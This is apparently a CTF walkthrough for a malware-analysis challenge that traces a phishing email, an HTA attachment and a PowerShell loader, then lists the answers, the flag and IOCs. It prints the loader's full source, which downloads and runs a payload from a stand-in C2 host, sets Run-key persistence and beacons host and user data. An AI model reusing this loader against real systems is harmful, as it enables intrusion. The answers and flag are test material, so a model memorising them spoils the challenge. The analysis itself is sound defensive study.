# Krampus Delivery — Walkthrough

## Challenge Metadata

| Field | Value |
|---|---|
| Event | North Pole CTF — 2026 Winter Edition (HackFury) |
| Challenge | Krampus Delivery |
| Author | tekila |
| Category | Malware Analysis |
| Difficulty | Intermediate |
| Points | 163 |
| Flag format | `HackFury{...}` |

## Scenario

Alabaster Snowball reported a suspicious email promising every elf a "Holiday Bonus". He swears he did not open the attachment, but his workstation has been acting strangely since December 16th. The SOC exported the original email. The task is to peel apart the delivery chain, extract the loader's configuration, and identify the indicators of compromise so the workshop can block them.

## Files Provided

* `krampus-delivery.7z` (password `infected`) → `Elf_Bonus_Notice.eml`, `README_FIRST.txt`

## Reconnaissance

```bash
7z x krampus-delivery.7z -pinfected
head -40 Elf_Bonus_Notice.eml
```

Relevant headers:

```
Return-Path: <payroll-noreply@n0rthpole-hr.invalid>
Received: from mail.n0rthpole-hr.invalid (unknown [198.51.100.77])
    by mx1.northpole.local (Postfix) with ESMTP id 4F2A91C3E7
    for <alabaster.snowball@northpole.local>; Wed, 16 Dec 2026 07:42:19 +0000 (UTC)
Authentication-Results: mx1.northpole.local;
    spf=fail (domain of n0rthpole-hr.invalid does not designate 198.51.100.77 as permitted sender) smtp.mailfrom=n0rthpole-hr.invalid;
    dkim=none; dmarc=fail (p=NONE) header.from=northpole.local
From: "North Pole HR & Payroll" <hr@northpole.local>
Reply-To: <bonus-desk@n0rthpole-hr.invalid>
```

Three things fall out immediately:

* The `From:` header displays `hr@northpole.local`, which is a spoof. The real envelope sender in `Return-Path:` is `payroll-noreply@n0rthpole-hr.invalid` (with a zero in "north"), and the only hop in the trusted zone is the `mx1.northpole.local` entry, which recorded the connecting IP as `198.51.100.77`.
* The `Authentication-Results:` line is explicit: `spf=fail (... does not designate 198.51.100.77 as permitted sender)`. DMARC also failed, but the SPF entry is the one that names the IP.
* `198.51.100.0/24` is RFC 5737 TEST-NET-2 documentation space, so its presence is itself an indicator.

## Enumeration — Attachment chain

### Stage 1: MIME → HTA

A base64-encoded part with `Content-Disposition: attachment; filename="Elf_Bonus_2026.pdf.hta"` was extracted directly with Python's `email` parser:

```python
import email
msg = email.message_from_file(open('Elf_Bonus_Notice.eml'))
for part in msg.walk():
    if part.get_filename() == 'Elf_Bonus_2026.pdf.hta':
        open('attachment.hta','wb').write(part.get_payload(decode=True))
```

The double extension `.pdf.hta` is designed to look like a PDF in the mail client, but the actual file is an HTML Application, which Windows opens with `mshta.exe`.

### Stage 2: HTA wrapper

The HTA contains a VBScript block that:

* Concatenates strings into `powershell.exe` (to defeat trivial string detection),
* Builds the argument string ` -NoP -NonI -W Hidden -Exec Bypass -enc `,
* Concatenates many `x = x & "...base64..."` lines into a single base64 blob,
* Runs `s.Run p & a & x, 0, False`.

Then it shows a decoy `MsgBox` that pretends the document is protected, so the elf dismisses it and thinks nothing happened.

`-EncodedCommand` in PowerShell expects **base64 of a UTF-16LE string**, so the concatenated blob is decoded with that pairing.

### Stage 3: PowerShell payload

```powershell
$ErrorActionPreference = 'SilentlyContinue'
if (-not (Test-Path 'C:\NorthPole\Workshop\sleigh.cfg')) { exit }   # guardrail
$k = 0x4b
$b = 'MGkoeWlxaSM/Pzs4cWRkIDkqJjs+OGY4Jy4iLCNlIiU9KiciL2lnaSgqJjsqIiwlaXFpAyooIA0+OTIwIDl/Jjs+OBQveCd6PXg5OBQoe38nFH8lLxQmfyc8fzl4NmlnaTgnLi47aXF4fXt7Z2khIj8/LjlpcXtleTY='
$c = (-join ([Convert]::FromBase64String($b) | ForEach-Object { [char]($_ -bxor $k) })) | ConvertFrom-Json
$d = Join-Path $env:APPDATA 'Microsoft\SantaSync\santasync.exe'
New-Item -ItemType Directory -Force -Path (Split-Path $d) | Out-Null
$w = New-Object ('Net.' + 'Web' + 'Client')
$w.Headers.Add('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; KrampusLoader/0.3)')
$w.DownloadFile($c.c2 + '/drop/coal.bin', $d)
Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' `
                 -Name 'SantaSync' -Value $d
Start-Process -WindowStyle Hidden $d
$beacon = @{ id = $c.campaign; host = $env:COMPUTERNAME; user = $env:USERNAME } |
          ConvertTo-Json -Compress
while ($true) {
  try { Invoke-RestMethod -Uri ($c.c2 + '/gate.php') -Method Post -Body $beacon -UserAgent 'KrampusLoader/0.3' } catch {}
  Start-Sleep -Seconds ([int]($c.sleep * (1 + (Get-Random -Minimum (-$c.jitter) -Maximum $c.jitter))))
}
```

Key behaviours:

* **Environment check**: aborts unless `C:\NorthPole\Workshop\sleigh.cfg` exists, which gates the loader to workshop machines only and prevents detonation inside a generic sandbox.
* **Config**: `$b` is the base64 of the single-byte XOR (`0x4b`) ciphertext of a JSON object.
* **Payload drop**: downloads `/drop/coal.bin` from the C2 and saves it as `%APPDATA%\Microsoft\SantaSync\santasync.exe`.
* **Persistence**: writes `HKCU:\Software\Microsoft\Windows\CurrentVersion\Run` value `SantaSync` → the dropped path.
* **Execution**: starts the dropped file hidden.
* **C2 beacon**: POSTs JSON `{id, host, user}` to `<c2>/gate.php` with `User-Agent: KrampusLoader/0.3`, sleeping `sleep ± jitter` seconds between beacons.

### Stage 4: Decrypting the config

```python
import base64
raw = base64.b64decode('MGkoeWlxaSM/Pzs4...')
print(bytes(b ^ 0x4b for b in raw).decode())
```

```json
{"c2":"https://krampus-sleigh.invalid","campaign":"HackFury{kr4mpus_d3l1v3rs_c04l_4nd_m4lw4r3}","sleep":3600,"jitter":0.2}
```

The `campaign` field is the flag. The C2 domain is `krampus-sleigh.invalid`.

## Attack Chain Summary

1. Spoofed `From:` header pretending to be `hr@northpole.local`, with the real envelope sender in a look-alike domain `n0rthpole-hr.invalid` and the connection from `198.51.100.77`.
2. MIME attachment `Elf_Bonus_2026.pdf.hta` dropped onto disk.
3. If opened, `mshta.exe` runs the HTA. Its VBScript concatenates `powershell.exe` and a base64 payload and executes it with `-Exec Bypass -enc`.
4. The PowerShell payload checks for a workshop marker file, decrypts its JSON config with single-byte XOR 0x4b, downloads `/drop/coal.bin` from `https://krampus-sleigh.invalid`, saves it as `%APPDATA%\Microsoft\SantaSync\santasync.exe`, persists via `HKCU` Run value `SantaSync`, runs the dropped file hidden, and then beacons to `/gate.php` every ~1 hour.

## Answers

### Q1 — Delivering IP (18 pts)

**`198.51.100.77`**

The `From:` header is spoofed. The only `Received:` hop added by the trusted mail server (`mx1.northpole.local`) records `unknown [198.51.100.77]` as the connecting peer.

### Q2 — Auth check that named the IP as not allowed (18 pts)

**`SPF`**

`spf=fail (domain of n0rthpole-hr.invalid does not designate 198.51.100.77 as permitted sender)`. SPF validates the envelope sender domain against the TCP peer IP, which is exactly what the failure message describes. DMARC also failed but did not name the IP; DKIM was absent; ARC was not present.

### Q3 — Real file type of the attachment (18 pts)

**`.hta - HTML Application, run by mshta.exe`**

`Content-Type: application/hta; name="Elf_Bonus_2026.pdf.hta"` and the body begins with `<html>` + `<HTA:APPLICATION ...>`. The `.pdf.` in the filename is cosmetic.

### Q4 — Format PowerShell `-EncodedCommand` expects (18 pts)

**`Base64 of UTF-16LE text`**

PowerShell documents `-EncodedCommand` as a base64 representation of the UTF-16LE encoding of the command string. Decoding the HTA's concatenated blob with this pairing produced valid PowerShell.

### Q5 — File that must exist for the loader to continue (21 pts)

**`C:\NorthPole\Workshop\sleigh.cfg`**

The first PowerShell statement is `if (-not (Test-Path 'C:\NorthPole\Workshop\sleigh.cfg')) { exit }`.

### Q6 — Registry Run value name used for persistence (21 pts)

**`SantaSync`**

`Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'SantaSync' -Value $d`.

### Q7 — C2 domain (21 pts)

**`krampus-sleigh.invalid`**

Taken from `$c.c2` in the decrypted JSON. The full URL is `https://krampus-sleigh.invalid`, but the question asks only for `domain.tld`.

### Q8 — Flag from the decrypted config (28 pts)

**`HackFury{kr4mpus_d3l1v3rs_c04l_4nd_m4lw4r3}`**

Stored in the `campaign` field of the loader's decrypted JSON configuration.

## Answer Table

| Question | Answer |
|---|---|
| Q1. Delivering IP | `198.51.100.77` |
| Q2. Auth check that named the IP | SPF |
| Q3. Real file type | `.hta` (HTML Application, mshta.exe) |
| Q4. `-EncodedCommand` format | Base64 of UTF-16LE text |
| Q5. Guardrail file | `C:\NorthPole\Workshop\sleigh.cfg` |
| Q6. Registry Run value name | `SantaSync` |
| Q7. C2 domain | `krampus-sleigh.invalid` |
| Q8. Flag | `HackFury{kr4mpus_d3l1v3rs_c04l_4nd_m4lw4r3}` |

## Key Commands Used

| Command | Purpose |
|---|---|
| `7z x krampus-delivery.7z -pinfected` | Extract the password-protected archive |
| Python `email.message_from_file` + `walk()` | Parse MIME and pull the attachment |
| `base64 -d` with UTF-16LE decode | Reverse `-EncodedCommand` payload |
| Python base64 + XOR 0x4b loop | Decrypt the loader JSON config |
| `artifacts/solve.py` | Run all stages end-to-end from the `.eml` |

## Indicators of Compromise

| Type | Value |
|---|---|
| Sender IP | `198.51.100.77` |
| Envelope sender domain | `n0rthpole-hr.invalid` |
| Attachment | `Elf_Bonus_2026.pdf.hta` (HTA) |
| Guardrail file | `C:\NorthPole\Workshop\sleigh.cfg` |
| Dropped payload path | `%APPDATA%\Microsoft\SantaSync\santasync.exe` |
| Persistence | `HKCU:\Software\Microsoft\Windows\CurrentVersion\Run\SantaSync` |
| C2 URL | `https://krampus-sleigh.invalid` |
| C2 drop endpoint | `/drop/coal.bin` |
| C2 beacon endpoint | `/gate.php` |
| User agents | `Mozilla/5.0 (Windows NT 10.0; KrampusLoader/0.3)`, `KrampusLoader/0.3` |
| Campaign ID | `HackFury{kr4mpus_d3l1v3rs_c04l_4nd_m4lw4r3}` |

## Lessons Learned

* Header spoofing lives in the `From:` line, which the client shows, and recipients confuse it with the envelope. SPF validates the TCP peer against the envelope domain and is the only check that names a specific IP in its failure reason.
* Attachments with a double extension (`name.pdf.hta`, `invoice.docx.lnk`) rely on filename-extension hiding in Explorer. The true file type is the `Content-Type` header and the first bytes of the body, not the pretty filename.
* `powershell -EncodedCommand` is a base64 wrapper around UTF-16LE text. Attackers break the base64 across many short string concatenations to defeat flat signature matching, but a single `re.findall` recovers it.
* Single-byte XOR with a small constant is a common loader-config "encryption" because it defeats `strings` without needing a real crypto library on the host.
* Guardrails such as `Test-Path 'C:\NorthPole\Workshop\sleigh.cfg'` are a static analyst's friend: they name exactly the environment the attacker expects, which is a strong indicator of targeting.

## Artifacts

* `artifacts/Elf_Bonus_Notice.eml` — original phishing email
* `artifacts/attachment.hta` — extracted HTA attachment
* `artifacts/stage2.ps1` — PowerShell payload after `-EncodedCommand` decode
* `artifacts/solve.py` — end-to-end unpacker from the `.eml` to the JSON config
* `krampus-delivery.7z` — original password-protected archive (`infected`)
